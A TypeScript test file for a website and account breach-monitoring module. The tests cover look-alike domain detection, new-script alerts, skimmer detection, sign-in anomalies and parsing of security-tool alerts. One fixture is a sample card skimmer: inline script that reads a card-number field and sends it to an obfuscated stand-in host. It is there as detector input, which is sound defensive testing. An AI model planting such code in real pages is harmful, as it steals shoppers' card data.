import { describe, expect, it } from "vitest";
import {
  accountAlerts, lookalikeOf, pageAlerts, pageValues, readPage, readToolAlerts, registrableDomain, severityFrom, siteLeakAlert, skimmerSigns,
} from "../../src/modules/breaches/watch.rules.js";

const home = (body: string) => readPage(`<html><head></head><body>${body}</body></html>`, "https://shop.example.co.in/");
const opts = { pageId: "p1", label: "Shop", sensitive: false };

describe("domains", () => {
  it("finds the registrable domain, including Indian second-level names", () => {
    expect(registrableDomain("cdn.shop.example.co.in")).toBe("example.co.in");
    expect(registrableDomain("www.google.com")).toBe("google.com");
    expect(registrableDomain("a.b.example.com.")).toBe("example.com");
  });
  it("spots look-alike domains but not the real ones", () => {
    expect(lookalikeOf("www.googletagmanager.com")).toBeNull();
    expect(lookalikeOf("cdn.jsdelivr.net")).toBeNull();
    expect(lookalikeOf("googletagmanager.com.cdn-stats.top")).toBe("googletagmanager.com");
    expect(lookalikeOf("g00gletagmanager.com")).toBe("googletagmanager.com");
    expect(lookalikeOf("razorpay-checkout.net")).toBe("razorpay.com");
    expect(lookalikeOf("rnzorpay.com")).toBe("razorpay.com");
    expect(lookalikeOf("example.com")).toBeNull();
    expect(lookalikeOf("mybank.in")).toBeNull();
  });
});

describe("website watch", () => {
  it("reads scripts, forms, frames and sensitive fields", () => {
    const p = home(`<script src="/app.js"></script><script src="https://cdn.jsdelivr.net/x.js"></script>
      <iframe src="https://www.youtube.com/embed/1"></iframe><form action="https://pay.other.com/collect"><input type="password" name="p"></form>
      <script>var a=1;</script><script type="application/ld+json">{"a":1}</script>`);
    expect(p.scripts).toEqual(["https://shop.example.co.in/app.js", "https://cdn.jsdelivr.net/x.js"]);
    expect(p.forms).toEqual(["https://pay.other.com/collect"]);
    expect(p.iframes).toEqual(["https://www.youtube.com/embed/1"]);
    expect(p.inline).toEqual(["var a=1;"]);
    expect(p.hasPassword).toBe(true);
    expect(pageValues(p).map((v) => `${v.kind}:${v.value}`).sort()).toEqual(["FORM:pay.other.com", "IFRAME:www.youtube.com", "SCRIPT:cdn.jsdelivr.net"]);
  });

  it("stays quiet on the first check and alerts on what is new later", () => {
    const before = home(`<script src="https://cdn.jsdelivr.net/x.js"></script>`);
    expect(pageAlerts(before, null, opts)).toEqual([]);
    const known = new Set(pageValues(before).map((v) => `${v.kind}:${v.value}`));
    expect(pageAlerts(before, known, opts)).toEqual([]);
    const after = home(`<script src="https://cdn.jsdelivr.net/x.js"></script><script src="https://stats.unknown-cdn.xyz/s.js"></script>`);
    const a = pageAlerts(after, known, opts);
    expect(a).toHaveLength(1);
    expect(a[0]).toMatchObject({ source: "WEBSITE", kind: "NEW_SCRIPT", severity: "MEDIUM" });
    expect(a[0]!.fingerprint).toBe("web:p1:new:SCRIPT:stats.unknown-cdn.xyz");
  });

  it("rates a new script higher on a page with card fields, and lower for known services", () => {
    const known = new Set<string>();
    const pay = home(`<input name="cardnumber"><script src="https://evil-cdn.xyz/a.js"></script><script src="https://www.googletagmanager.com/gtm.js"></script>`);
    const a = pageAlerts(pay, known, opts);
    expect(a.find((x) => x.details.host === "evil-cdn.xyz")?.severity).toBe("HIGH");
    expect(a.find((x) => x.details.host === "www.googletagmanager.com")?.severity).toBe("LOW");
  });

  it("always flags look-alike domains, bare IPs and skimmer code, even on the first check", () => {
    const p = home(`<input autocomplete="cc-number"><script src="https://googletagmanager.com.cdn-stats.top/gtm.js"></script>
      <script src="https://203.0.113.9/x.js"></script>
      <script>var c=document.querySelector('#cardnumber').value; new Image().src=atob('aHR0cHM6Ly9ldmlsLnh5ei8/Yz0=')+c;</script>`);
    const kinds = pageAlerts(p, null, opts).map((x) => `${x.kind}:${x.severity}`).sort();
    expect(kinds).toEqual(["LOOKALIKE_DOMAIN:CRITICAL", "SCRIPT_FROM_IP:HIGH", "SKIMMER_CODE:CRITICAL"]);
  });

  it("doesn't call ordinary code a skimmer", () => {
    expect(skimmerSigns("document.querySelector('#q').value; fetch('/api/search')", "example.com")).toEqual([]);
    expect(skimmerSigns("var n = form.cardnumber.value; fetch('https://api.razorpay.com/v1/pay')", "example.com")).toEqual([]);
  });
});

describe("account activity", () => {
  const at = new Date("2026-12-08T10:15:00Z");
  it("turns sign-in events and bursts into alerts", () => {
    const a = accountAlerts({
      events: [
        { userId: "u1", name: "Asha", type: "refresh_token_reuse", createdAt: at },
        { userId: "u2", name: "Ravi", type: "account_locked", createdAt: at },
      ],
      exports: [{ actorId: "u3", name: "Meera", hour: new Date("2026-12-08T10:00:00Z"), count: 40, actions: ["dsr.export.downloaded"] }],
      deletions: [], changes: [],
    });
    expect(a.map((x) => `${x.kind}:${x.severity}`)).toEqual(["SESSION_THEFT:HIGH", "ACCOUNT_LOCKED:MEDIUM", "MASS_EXPORT:HIGH"]);
  });
  it("treats three locked accounts in one hour as one password attack", () => {
    const events = ["a", "b", "c"].map((u) => ({ userId: u, name: u.toUpperCase(), type: "account_locked", createdAt: at }));
    const a = accountAlerts({ events, exports: [], deletions: [], changes: [] });
    expect(a).toHaveLength(1);
    expect(a[0]).toMatchObject({ kind: "PASSWORD_ATTACK", severity: "HIGH" });
  });
});

describe("security tool alerts", () => {
  it("reads plain JSON", () => {
    expect(readToolAlerts({ title: "Database dump downloaded", severity: "critical", description: "From 10.0.0.5", id: "42" }))
      .toEqual([{ title: "Database dump downloaded", severity: "CRITICAL", summary: "From 10.0.0.5", externalId: "42", occurredAt: null }]);
  });
  it("reads Alertmanager / Grafana and skips resolved alerts", () => {
    const a = readToolAlerts({ alerts: [
      { status: "firing", labels: { alertname: "MassExport", severity: "warning" }, annotations: { summary: "Many rows exported" }, fingerprint: "f1", startsAt: "2026-12-08T10:00:00Z" },
      { status: "resolved", labels: { alertname: "Old" } },
    ] });
    expect(a).toEqual([{ title: "Many rows exported", severity: "MEDIUM", summary: "", externalId: "f1", occurredAt: "2026-12-08T10:00:00Z" }]);
  });
  it("reads Wazuh levels and GuardDuty findings", () => {
    expect(readToolAlerts({ rule: { level: 12, description: "Brute force" }, agent: { name: "web1" }, id: "9" })[0])
      .toMatchObject({ title: "Brute force (web1)", severity: "CRITICAL", externalId: "9" });
    expect(readToolAlerts({ "detail-type": "GuardDuty Finding", detail: { severity: 7.5, title: "S3 data exfiltration", id: "gd1" } })[0])
      .toMatchObject({ title: "S3 data exfiltration", severity: "HIGH", externalId: "gd1" });
  });
  it("rejects bodies with no alert in them", () => {
    expect(readToolAlerts({ hello: "world" })).toEqual([]);
    expect(severityFrom("whatever")).toBe("MEDIUM");
  });
});

describe("leak checks", () => {
  it("marks a site breach with passwords as critical", () => {
    const a = siteLeakAlert("example.in", { Name: "Example", Title: "Example", Domain: "example.in", BreachDate: "2025-04-01", PwnCount: 1200, DataClasses: ["Email addresses", "Passwords"] });
    expect(a).toMatchObject({ source: "LEAK", severity: "CRITICAL", fingerprint: "leak:site:example.in:Example" });
  });
});
